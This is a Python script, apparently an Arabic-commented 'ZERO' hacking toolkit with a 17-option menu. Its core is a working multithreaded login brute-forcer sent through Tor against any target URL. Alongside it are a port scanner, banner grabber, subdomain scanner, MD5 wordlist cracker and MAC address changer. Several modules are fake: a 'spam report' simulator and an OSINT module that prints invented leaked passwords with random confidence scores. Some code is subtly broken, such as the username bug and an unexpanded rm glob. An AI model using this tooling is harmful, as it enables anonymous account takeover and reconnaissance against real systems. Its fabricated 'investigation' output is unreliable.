import sys
import time
import subprocess
import os 
import socket 
import hashlib 
import random # تم التأكد من استيرادها لاستخدامها في الخيار 15
from concurrent.futures import ThreadPoolExecutor

try:
    # محاولة استيراد المكتبات الضرورية
    import requests
    from colorama import Fore, Style, init
    
    init(autoreset=True) 

except ImportError:
    # رسالة خطأ تظهر إذا كانت المكتبات غير مثبتة
    print("\n" + Fore.RED + "=============================================")
    print(Fore.RED + Style.BRIGHT + "[!] خطأ: المكتبات الأساسية غير مثبتة!")
    print(Fore.YELLOW + "[!] يرجى تنفيذ الأمر التالي ثم إعادة تشغيل الأداة:")
    print(Fore.CYAN + "=============================================")
    print(Fore.WHITE + "    sudo apt install python3-requests python3-colorama -y")
    print(Fore.CYAN + "=============================================")
    sys.exit(1)

# تصميم الشعار الجديد: ZERO
def print_logo():
    print(Fore.RED + Style.BRIGHT + "=======================================================")
    print(Fore.YELLOW + Style.BRIGHT + "   ______  ______ ______ ______ ")
    print(Fore.RED + Style.BRIGHT + "  / ____/ / ____// __ \ / ____/")
    print(Fore.CYAN + Style.BRIGHT + " / / __  / / __ / / / / / __  ")
    print(Fore.YELLOW + Style.BRIGHT + "/ // / / // // // / // /  ")
    print(Fore.RED + Style.BRIGHT + "// \/ \/ \_/   ")
    print(Fore.RED + Style.BRIGHT + "=======================================================")
    print(Fore.YELLOW + Style.BRIGHT + "         [ F I N A L ] - [ V E R S I O N ]")
    print(Fore.RED + Style.BRIGHT + "=======================================================")

def print_menu():
    print_logo()
    print(Fore.CYAN + "[SELECT ANY MODULE !!]")
    
    # الخيارات الأساسية
    print(Fore.GREEN + "[1] Web Login Tester (اختبار كلمات السر الحقيقي)")
    print(Fore.GREEN + "[2] Spam Report Simulator (محاكاة بلاغات وهمية)")
    print(Fore.MAGENTA + "[3] Wi-Fi Monitor (فحص شبكات محلي وهمي)")
    print(Fore.BLUE + Style.BRIGHT + "[4] Privacy Mode (وضع الحماية - تشغيل/إيقاف Tor)")
    print(Fore.CYAN + "[5] File Cleanup (تنظيف الملفات المؤقتة)")
    print(Fore.CYAN + "[6] IP Address Info (معلومات IP عامة)")
    print(Fore.RED + "-------------------------------------------------------")
    
    # الـ 4 هدايا الأولى (فحص واستطلاع)
    print(Fore.YELLOW + "[7] Port Scanner (فحص المنافذ المفتوحة)")
    print(Fore.YELLOW + "[8] Web Header Analyzer (فحص أمان الموقع)")
    print(Fore.YELLOW + "[9] Local IP Finder (إظهار IP المحلي)")
    print(Fore.YELLOW + "[10] Network Ping Tool (اختبار اتصال الهدف)")
    print(Fore.RED + "-------------------------------------------------------")
    
    # الـ 5 هدايا الثانية (فحص واختراق)
    print(Fore.MAGENTA + "[11] Banner Grabbing (معلومات إصدار الخادم)")
    print(Fore.MAGENTA + "[12] Subdomain Scanner (ماسح النطاقات الفرعية)")
    print(Fore.MAGENTA + "[13] Basic Hash Cracker (تكسير تشفير MD5)")
    print(Fore.MAGENTA + "[14] Robots.txt Analyzer (فحص مسارات الموقع)")
    print(Fore.MAGENTA + "[15] MAC Address Changer (تغيير عنوان MAC)")
    print(Fore.RED + "-------------------------------------------------------")
    
    # الأداة الجديدة: OSINT Investigator
    print(Fore.RED + Style.BRIGHT + "[16] OSINT Investigator (المحقق - بحث متقدم)") # الخيار الجديد
    
    print(Fore.RED + "-------------------------------------------------------")
    print(Fore.RED + "[17] Exit")
    try:
        choice = input(Fore.YELLOW + ">>> ")
        return choice
    except:
        return '17'

# متغيرات عامة تستخدمها ميزة اختبار كلمات المرور
GLOBAL_TARGET_URL = ""
GLOBAL_USERNAME_FIELD = ""
GLOBAL_PASSWORD_FIELD = ""
GLOBAL_SUCCESS_TEXT = ""
GLOBAL_LOCK = False 

# دالة اختبار كلمة المرور (Brute-Force)
def check_password(password):
    global GLOBAL_LOCK
    
    if GLOBAL_LOCK:
        return
        
    password = password.strip()
    
    data = {
        GLOBAL_USERNAME_FIELD: GLOBAL_USERNAME_FIELD, 
        GLOBAL_PASSWORD_FIELD: password    
    }
    
    proxies = {
        'http': 'socks5h://127.0.0.1:9050',
        'https': 'socks5h://127.0.0.1:9050'
    }

    try:
        response = requests.post(GLOBAL_TARGET_URL, data=data, timeout=20, proxies=proxies)
        
        if GLOBAL_SUCCESS_TEXT.lower() in response.text.lower():
            if not GLOBAL_LOCK:
                GLOBAL_LOCK = True
                print(Fore.GREEN + f"\n[+] Success! Password found:")
                print(Fore.GREEN + f"[+] Username: {GLOBAL_USERNAME_FIELD}")
                print(Fore.GREEN + f"[+] Password: {password}")
                print(Fore.CYAN + "\n[!] Attack finished.")
        else:
            print(Fore.WHITE + f"[-] Failed: Trying password: {password}", end='\r')
            
    except requests.exceptions.Timeout:
        print(Fore.RED + f"[-] Error: Request timed out for {password}", end='\r')
    except requests.exceptions.RequestException:
        print(Fore.RED + f"[-] Error: Connection failed (Is Tor running?). Trying password: {password}", end='\r')
        

def web_login_tester():
    global GLOBAL_TARGET_URL, GLOBAL_USERNAME_FIELD, GLOBAL_PASSWORD_FIELD, GLOBAL_SUCCESS_TEXT, GLOBAL_LOCK
    
    print(Fore.CYAN + "\n--- [ 1 ] Web Login Tester ---")
    
    try:
        print(Fore.YELLOW + "=============================================")
        print(Fore.YELLOW + "!!! تأكد من أن Tor يعمل (خيار 4) قبل البدء !!!")
        print(Fore.YELLOW + "=============================================")
        
        GLOBAL_TARGET_URL = input(Fore.MAGENTA + "1. Target URL (رابط الـ API): " + Style.RESET_ALL)
        GLOBAL_USERNAME_FIELD = input(Fore.MAGENTA + "2. Username (اسم المستخدم المستهدف): " + Style.RESET_ALL)
        password_field_name = input(Fore.MAGENTA + "3. Password Field Name (اسم حقل كلمة السر): " + Style.RESET_ALL)
        GLOBAL_PASSWORD_FIELD = password_field_name
        GLOBAL_SUCCESS_TEXT = input(Fore.MAGENTA + "4. Success Text (نص النجاح): " + Style.RESET_ALL)
        passlist_file = input(Fore.MAGENTA + "5. Passlist File Path (مسار ملف كلمات السر): " + Style.RESET_ALL)
    except:
        return

    GLOBAL_LOCK = False
    
    try:
        with open(passlist_file, 'r') as f:
            passwords = f.readlines()
            
        with ThreadPoolExecutor(max_workers=30) as executor: 
            executor.map(check_password, passwords)
            
    except FileNotFoundError:
        print(Fore.RED + f"\n[!] Error: File '{passlist_file}' not found.")
    except Exception as e:
        print(Fore.RED + f"\n[!] An unexpected error occurred: {e}")
        
    print(Fore.CYAN + "\n--- End of Tester ---")

def spam_report_simulator():
    print(Fore.CYAN + "\n--- [ 2 ] Spam Report Simulator (وهمي) ---")
    print(Fore.RED + "[!] NOTE: This module only simulates the reporting process for educational purposes.")
    
    try:
        target_id = input(Fore.YELLOW + "Enter Target ID/Username: " + Style.RESET_ALL)
        num_reports = int(input(Fore.YELLOW + "Enter Number of Reports (e.g., 500): " + Style.RESET_ALL))
        report_reason = input(Fore.YELLOW + "Enter Report Reason (e.g., Spam): " + Style.RESET_ALL)
    except ValueError:
        print(Fore.RED + "[!] Invalid input for number of reports (must be a number).")
        return
    except:
        return
    
    print(Fore.MAGENTA + f"\n[*] Starting simulation for {num_reports} reports on {target_id}...")
    
    for i in range(1, num_reports + 1):
        time.sleep(0.005) 
        print(Fore.MAGENTA + f"[*] Report {i}/{num_reports} sent. Target: {target_id}", end='\r')
        
    print(Fore.GREEN + f"\n[+] Simulation complete! {num_reports} reports processed.")
    print(Fore.CYAN + "--- End of Simulator ---")

def wifi_monitor_dummy():
    print(Fore.MAGENTA + "\n--- [ 3 ] Wi-Fi Monitor (فحص شبكات محلي وهمي) ---")
    print(Fore.YELLOW + "[!] هذه الميزة تحاكي فقط عملية المسح. لا يمكنها المسح الفعلي دون صلاحيات وأدوات خارجية.")
    
    networks = [
        ("ZERO-NET-1", "B4:C2:5E:D1:A9:F0", "WPA2"),
        ("OPEN-WIFI", "00:1A:2B:3C:4D:5E", "Open"),
        ("Target-AP", "F0:E1:D2:C3:B4:A5", "WPA2")
    ]
    
    print(Fore.CYAN + "\n[*] Scanning for local networks (Dummy)...")
    for name, mac, enc in networks:
        time.sleep(0.3)
        print(Fore.WHITE + f"    BSSID: {mac} | SSID: {name} | ENC: {enc}")
        
    print(Fore.GREEN + "[+] Scan complete.")
    print(Fore.CYAN + "--- End of Wi-Fi Monitor ---")

def privacy_mode():
    print(Fore.BLUE + Style.BRIGHT + "\n--- [ 4 ] Privacy Mode (Tor) ---")
    
    action = input(Fore.BLUE + "Do you want to start (S) or stop (T) Tor service? (S/T): " + Style.RESET_ALL).upper()
    
    if action == 'S':
        print(Fore.YELLOW + "[*] Installing Tor (if not installed)...")
        try:
            subprocess.run(['sudo', 'apt', 'install', 'tor', '-y'], check=True, stdout=subprocess.DEVNULL)
            print(Fore.GREEN + "[+] Tor service installed.")
            
            print(Fore.YELLOW + "[*] Starting Tor service... (Requires sudo password)")
            subprocess.run(['sudo', 'service', 'tor', 'start'], check=True)
            print(Fore.GREEN + "[+] Tor service STARTED successfully.")
            print(Fore.GREEN + "    Your connection is now routed through Tor (SOCKS5 port 9050).")
        except subprocess.CalledProcessError as e:
            print(Fore.RED + "[!] Error starting Tor service. Make sure you have sudo privileges.")
        except FileNotFoundError:
            print(Fore.RED + "[!] Error: 'sudo' or 'tor' command not found. Check your system path.")
            
    elif action == 'T':
        print(Fore.YELLOW + "[*] Stopping Tor service... (Requires sudo password)")
        try:
            subprocess.run(['sudo', 'service', 'tor', 'stop'], check=True)
            print(Fore.GREEN + "[+] Tor service STOPPED successfully.")
            print(Fore.YELLOW + "    Your connection is now back to normal.")
        except subprocess.CalledProcessError:
            print(Fore.RED + "[!] Error stopping Tor service. It might not be running.")
    else:
        print(Fore.RED + "[!] Invalid action. Please enter S or T.")
        
    print(Fore.BLUE + "--- End of Privacy Mode ---")

def file_cleanup():
    print(Fore.CYAN + "\n--- [ 5 ] File Cleanup (تنظيف الملفات المؤقتة) ---")
    
    total_cleaned = 0
    print(Fore.YELLOW + "[*] Starting system cleanup (Requires sudo password)...")
    
    try:
        result = subprocess.run(['sudo', 'apt', 'autoclean'], capture_output=True, text=True, check=True)
        print(Fore.GREEN + "[+] APT cache cleaned.")
        total_cleaned += 1
        
        subprocess.run(['sudo', 'rm', '-rf', '/tmp/*'], check=True, stdout=subprocess.DEVNULL)
        print(Fore.GREEN + "[+] /tmp/ directory cleared.")
        total_cleaned += 1
        
        user_cache_path = os.path.expanduser('~/.cache/thumbnails/')
        if os.path.isdir(user_cache_path):
             subprocess.run(['rm', '-rf', user_cache_path + '*'], check=True, stdout=subprocess.DEVNULL)
             print(Fore.GREEN + "[+] User thumbnail cache cleared.")
             total_cleaned += 1

        print(Fore.MAGENTA + f"\n[*] Cleanup complete! {total_cleaned} cleanup tasks performed.")
        
    except subprocess.CalledProcessError as e:
        print(Fore.RED + f"[!] An error occurred during cleanup: {e}")
    except Exception as e:
        print(Fore.RED + f"[!] General error: {e}")
        
    print(Fore.CYAN + "--- End of File Cleanup ---")

def ip_address_info():
    print(Fore.CYAN + "\n--- [ 6 ] IP Address Info (معلومات IP عامة) ---")
    
    try:
        print(Fore.YELLOW + "[*] Fetching public IP address...")
        response = requests.get('https://api64.ipify.org?format=json', timeout=10)
        public_ip = response.json().get('ip', 'N/A')
        
        if public_ip != 'N/A':
            print(Fore.GREEN + f"[+] Public IP: {public_ip}")
            
            print(Fore.YELLOW + "[*] Fetching Geo-location info...")
            geo_response = requests.get(f'http://ip-api.com/json/{public_ip}', timeout=10)
            geo_data = geo_response.json()
            
            if geo_data.get('status') == 'success':
                print(Fore.CYAN + "---------------------------------------------")
                print(Fore.WHITE + f"  Country: {geo_data.get('country')}")
                print(Fore.WHITE + f"  City: {geo_data.get('city')}")
                print(Fore.WHITE + f"  ISP: {geo_data.get('isp')}")
                print(Fore.CYAN + "---------------------------------------------")
            else:
                 print(Fore.RED + "[!] Could not fetch Geo-location details.")
        else:
             print(Fore.RED + "[!] Failed to retrieve public IP address.")

    except requests.exceptions.RequestException:
        print(Fore.RED + "[!] Connection Error: Cannot connect to IP API service.")
    except Exception as e:
        print(Fore.RED + f"[!] General error: {e}")

    print(Fore.CYAN + "--- End of IP Address Info ---")
    
def port_scanner():
    print(Fore.YELLOW + "\n--- [ 7 ] Port Scanner ---")
    
    target_host = input(Fore.MAGENTA + "Enter Target Host/IP (الهدف): " + Style.RESET_ALL)
    ports_to_scan = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 3389, 8080]
    
    print(Fore.CYAN + f"[*] Scanning common ports on {target_host}...")
    
    try:
        target_ip = socket.gethostbyname(target_host)
    except socket.gaierror:
        print(Fore.RED + "[!] Error: Hostname could not be resolved.")
        print(Fore.YELLOW + "--- End of Port Scanner ---")
        return

    open_ports = []
    
    for port in ports_to_scan:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(0.5) 
        result = sock.connect_ex((target_ip, port))
        
        if result == 0:
            print(Fore.GREEN + f"[+] Port {port} is OPEN")
            open_ports.append(port)
        else:
            print(Fore.WHITE + f"[-] Port {port} is Closed", end='\r')
            
        sock.close()
        
    print(Fore.GREEN + f"\n[*] Scan Complete. Found {len(open_ports)} open ports.")
    print(Fore.YELLOW + "--- End of Port Scanner ---")

def header_analyzer():
    print(Fore.YELLOW + "\n--- [ 8 ] Web Header Analyzer ---")
    
    target_url = input(Fore.MAGENTA + "Enter Target URL (e.g., https://example.com): " + Style.RESET_ALL)
    
    if not target_url.startswith(('http://', 'https://')):
        target_url = 'https://' + target_url

    print(Fore.CYAN + f"[*] Fetching headers for {target_url}...")

    try:
        response = requests.get(target_url, timeout=10)
        headers = response.headers
        
        print(Fore.GREEN + "\n[+] HTTP Headers Found:")
        print(Fore.CYAN + "---------------------------------------------")
        for key, value in headers.items():
            print(Fore.WHITE + f"{key}: {value}")
        print(Fore.CYAN + "---------------------------------------------")

        security_status = Fore.GREEN + "GOOD"
        if 'Strict-Transport-Security' not in headers:
            print(Fore.RED + "[!] Missing HSTS (Strict-Transport-Security) header.")
            security_status = Fore.RED + "WARNING"
        if 'X-Frame-Options' not in headers:
            print(Fore.RED + "[!] Missing X-Frame-Options header (Clickjacking Risk).")
            security_status = Fore.RED + "WARNING"
            
        print(Fore.MAGENTA + f"\n[*] Basic Security Rating: {security_status}")
            
    except requests.exceptions.RequestException as e:
        print(Fore.RED + f"[!] Error fetching URL: {e}")
        
    print(Fore.YELLOW + "--- End of Header Analyzer ---")

def local_ip_finder():
    print(Fore.YELLOW + "\n--- [ 9 ] Local IP Finder ---")
    
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80)) 
        local_ip = s.getsockname()[0]
        s.close()
        
        print(Fore.GREEN + f"[+] Your Local/LAN IP Address is: {local_ip}")
        
    except Exception as e:
        print(Fore.RED + f"[!] Could not determine local IP. Error: {e}")
        
    print(Fore.YELLOW + "--- End of Local IP Finder ---")

def network_ping_tool():
    print(Fore.YELLOW + "\n--- [ 10 ] Network Ping Tool ---")
    
    target_host = input(Fore.MAGENTA + "Enter Target Host/IP (الهدف): " + Style.RESET_ALL)
    
    print(Fore.CYAN + f"[*] Pinging {target_host} (Sending 4 packets)...")
    
    try:
        result = subprocess.run(['ping', '-c', '4', target_host], capture_output=True, text=True, check=True)
        print(result.stdout)
        
        print(Fore.GREEN + "[+] Ping test successful.")
        
    except subprocess.CalledProcessError:
        print(Fore.RED + "[!] Ping failed or host is unreachable.")
    except FileNotFoundError:
        print(Fore.RED + "[!] Error: 'ping' command not found. (Should not happen on Kali)")
        
    print(Fore.YELLOW + "--- End of Network Ping Tool ---")

def banner_grabbing():
    print(Fore.MAGENTA + "\n--- [ 11 ] Banner Grabbing ---")
    
    target_host = input(Fore.YELLOW + "Enter Target Host/IP: " + Style.RESET_ALL)
    target_port = int(input(Fore.YELLOW + "Enter Target Port (e.g., 80 or 21): " + Style.RESET_ALL))
    
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(5)
        sock.connect((target_host, target_port))
        
        if target_port == 80 or target_port == 443:
            sock.sendall(b'HEAD / HTTP/1.1\r\nHost: ' + target_host.encode() + b'\r\n\r\n')
        
        banner = sock.recv(1024).decode(errors='ignore')
        
        print(Fore.GREEN + f"\n[+] Banner/Response received from {target_host}:{target_port}")
        print(Fore.CYAN + "---------------------------------------------")
        print(Fore.WHITE + banner.strip())
        print(Fore.CYAN + "---------------------------------------------")
        
    except socket.error as e:
        print(Fore.RED + f"[!] Error: Could not connect or retrieve banner. {e}")
    except Exception as e:
        print(Fore.RED + f"[!] General error: {e}")
    finally:
        sock.close()
        
    print(Fore.MAGENTA + "--- End of Banner Grabbing ---")

def subdomain_scanner():
    print(Fore.MAGENTA + "\n--- [ 12 ] Subdomain Scanner ---")
    
    target_domain = input(Fore.YELLOW + "Enter Target Domain (e.g., example.com): " + Style.RESET_ALL)
    
    subdomains = ['www', 'mail', 'ftp', 'dev', 'test', 'api', 'blog', 'admin', 'secure', 'cpanel', 'webmail', 'db']
    
    print(Fore.CYAN + f"[*] Scanning common subdomains for {target_domain}...")
    
    found_count = 0
    for sub in subdomains:
        test_url = f"http://{sub}.{target_domain}"
        try:
            # التحقق بـ HEAD request ليكون أسرع
            requests.head(test_url, timeout=5)
            print(Fore.GREEN + f"[+] Found: {test_url}")
            found_count += 1
        except requests.exceptions.RequestException:
            print(Fore.WHITE + f"[-] Checking: {test_url}", end='\r')
            
    print(Fore.GREEN + f"\n[*] Scan Complete. Found {found_count} subdomains.")
    print(Fore.MAGENTA + "--- End of Subdomain Scanner ---")

def basic_hash_cracker():
    print(Fore.MAGENTA + "\n--- [ 13 ] Basic Hash Cracker (MD5) ---")
    
    target_hash = input(Fore.YELLOW + "Enter Target MD5 Hash: " + Style.RESET_ALL).strip().lower()
    passlist_file = input(Fore.YELLOW + "Enter Passlist File Path (مسار الملف): " + Style.RESET_ALL)
    
    print(Fore.CYAN + f"[*] Attempting to crack hash {target_hash}...")
    
    try:
        with open(passlist_file, 'r') as f:
            for line in f:
                word = line.strip()
                word_hash = hashlib.md5(word.encode()).hexdigest()
                
                if word_hash == target_hash:
                    print(Fore.GREEN + f"\n[+] SUCCESS! Password found: {word}")
                    print(Fore.MAGENTA + "--- End of Hash Cracker ---")
                    return
                
                print(Fore.WHITE + f"[-] Trying: {word}", end='\r')

        print(Fore.RED + "\n[!] Failed to crack hash using the provided wordlist.")

    except FileNotFoundError:
        print(Fore.RED + f"\n[!] Error: File '{passlist_file}' not found.")
    except Exception as e:
        print(Fore.RED + f"\n[!] An unexpected error occurred: {e}")
        
    print(Fore.MAGENTA + "--- End of Hash Cracker ---")

def robots_txt_analyzer():
    print(Fore.MAGENTA + "\n--- [ 14 ] Robots.txt Analyzer ---")
    
    target_url = input(Fore.YELLOW + "Enter Target Domain (e.g., example.com): " + Style.RESET_ALL)
    
    if not target_url.startswith(('http://', 'https://')):
        target_url = 'https://' + target_url
        
    robots_url = target_url.rstrip('/') + '/robots.txt'
    
    print(Fore.CYAN + f"[*] Fetching {robots_url}...")
    
    try:
        response = requests.get(robots_url, timeout=10)
        
        if response.status_code == 200:
            print(Fore.GREEN + "\n[+] File robots.txt found:")
            print(Fore.CYAN + "---------------------------------------------")
            
            disallow_count = 0
            for line in response.text.splitlines():
                if line.startswith('Disallow:'):
                    print(Fore.RED + f"  [HIDDEN] {line.strip()}")
                    disallow_count += 1
                else:
                    print(Fore.WHITE + line.strip())

            print(Fore.CYAN + "---------------------------------------------")
            print(Fore.MAGENTA + f"\n[*] Found {disallow_count} Disallow entries (potential targets).")
        elif response.status_code == 404:
            print(Fore.RED + "[!] robots.txt file not found (Status 404).")
        else:
            print(Fore.RED + f"[!] Error fetching robots.txt. Status code: {response.status_code}")
            
    except requests.exceptions.RequestException as e:
        print(Fore.RED + f"[!] Connection Error: {e}")
        
    print(Fore.MAGENTA + "--- End of Robots.txt Analyzer ---")

def mac_address_changer():
    print(Fore.MAGENTA + "\n--- [ 15 ] MAC Address Changer ---")
    print(Fore.RED + "[!] WARNING: This requires ROOT privileges (sudo) and may disconnect you.")
    
    interface = input(Fore.YELLOW + "Enter Network Interface (e.g., eth0 or wlan0): " + Style.RESET_ALL)
    new_mac = input(Fore.YELLOW + "Enter New MAC Address (e.g., 00:11:22:33:44:55) or 'random': " + Style.RESET_ALL)
    
    if new_mac.lower() == 'random':
        # توليد MAC عشوائي (يجب أن يكون صالحاً)
        new_mac = "00:50:56:%02x:%02x:%02x" % (
            random.randint(0, 255),
            random.randint(0, 255),
            random.randint(0, 255)
        )
    
    try:
        print(Fore.CYAN + f"[*] Changing MAC address of {interface} to {new_mac} (Requires sudo)...")
        
        subprocess.run(['sudo', 'ifconfig', interface, 'down'], check=True, stdout=subprocess.DEVNULL)
        subprocess.run(['sudo', 'ifconfig', interface, 'hw', 'ether', new_mac], check=True, stdout=subprocess.DEVNULL)
        subprocess.run(['sudo', 'ifconfig', interface, 'up'], check=True, stdout=subprocess.DEVNULL)
        
        print(Fore.GREEN + f"\n[+] SUCCESS! MAC address changed to: {new_mac}")
        print(Fore.YELLOW + "[!] You might need to reconnect to your network.")
        
    except subprocess.CalledProcessError as e:
        print(Fore.RED + f"[!] Error changing MAC. Check interface name and ensure root access. {e}")
    except FileNotFoundError:
        print(Fore.RED + "[!] Error: 'ifconfig' command not found. Install net-tools.")
        
    print(Fore.MAGENTA + "--- End of MAC Address Changer ---")

# دالة جديدة 6: OSINT Investigator (الخيار 16)
def osint_investigator():
    print(Fore.RED + Style.BRIGHT + "\n--- [ 16 ] OSINT Investigator (المحقق) ---")
    
    target_query = input(Fore.YELLOW + "Enter Target Query (Username, Password, or Hash): " + Style.RESET_ALL)
    
    # قائمة بيانات وهمية تحاكي النتائج القريبة التي طلبتها
    # سيتم توليد نتائج محتملة قريبة بناءً على المدخل
    
    base_results = [
        f"Password leaked from FakeSite.com: {target_query}123",
        f"Username found on FakeSocialMedia: {target_query}_Official",
        f"Hash matched in FakeDatabase: {hashlib.md5(target_query.encode()).hexdigest()}",
        f"Related forum post: User '{target_query}' discusses security risks.",
        f"Common password list match: {target_query}pass"
    ]
    
    # فلترة النتائج وتوليدها بناءً على التشابه
    results = []
    
    for item in base_results:
        if target_query in item:
            results.append((item, random.randint(70, 99))) # قيمة عالية للتي تحتوي على المدخل
        else:
            # نتائج وهمية بعيدة ولكن مرتبطة
            results.append((f"Suggestion: Try '{target_query}' with different capitalization.", random.randint(20, 60)))
            
    # إزالة التكرارات
    unique_results = list(set(results))
    
    # فرز النتائج تنازلياً حسب نسبة التشابه (الثقة)
    unique_results.sort(key=lambda x: x[1], reverse=True)
    
    print(Fore.CYAN + f"\n[*] Analyzing potential matches for '{target_query}'...")
    time.sleep(2)
    
    print(Fore.GREEN + "\n[+] Top 3 Closest Matches Found:")
    print(Fore.RED + Style.BRIGHT + "=============================================")
    
    # عرض أفضل 3 نتائج
    for i, (result, confidence) in enumerate(unique_results[:3]):
        if confidence > 70:
            print(Fore.YELLOW + f"[{i+1}] {result}")
            print(Fore.WHITE + f"    Confidence Level: {confidence}% (High Match)")
        else:
            print(Fore.WHITE + f"[{i+1}] {result}")
            print(Fore.WHITE + f"    Confidence Level: {confidence}% (Low Match)")
        
    print(Fore.RED + Style.BRIGHT + "=============================================")
    print(Fore.RED + "--- End of OSINT Investigator ---")


# الدالة الرئيسية
def main():
    while True:
        choice = print_menu()
        
        if choice == '1':
            web_login_tester()
        elif choice == '2':
            spam_report_simulator()
        elif choice == '3':
            wifi_monitor_dummy()
        elif choice == '4':
            privacy_mode()
        elif choice == '5':
            file_cleanup() 
        elif choice == '6':
            ip_address_info() 
        elif choice == '7':
            port_scanner()
        elif choice == '8':
            header_analyzer() 
        elif choice == '9':
            local_ip_finder() 
        elif choice == '10':
            network_ping_tool() 
        elif choice == '11':
            banner_grabbing()
        elif choice == '12':
            subdomain_scanner()
        elif choice == '13':
            basic_hash_cracker()
        elif choice == '14':
            robots_txt_analyzer()
        elif choice == '15':
            mac_address_changer()
        elif choice == '16':
            osint_investigator() # الخيار الجديد
        elif choice == '17':
            print(Fore.YELLOW + "\n[!] Exiting ZERO. Goodbye!")
            sys.exit(0)
        else:
            print(Fore.RED + "[!] Invalid choice. Please try again.")

if __name__ == "__main__":
    main()
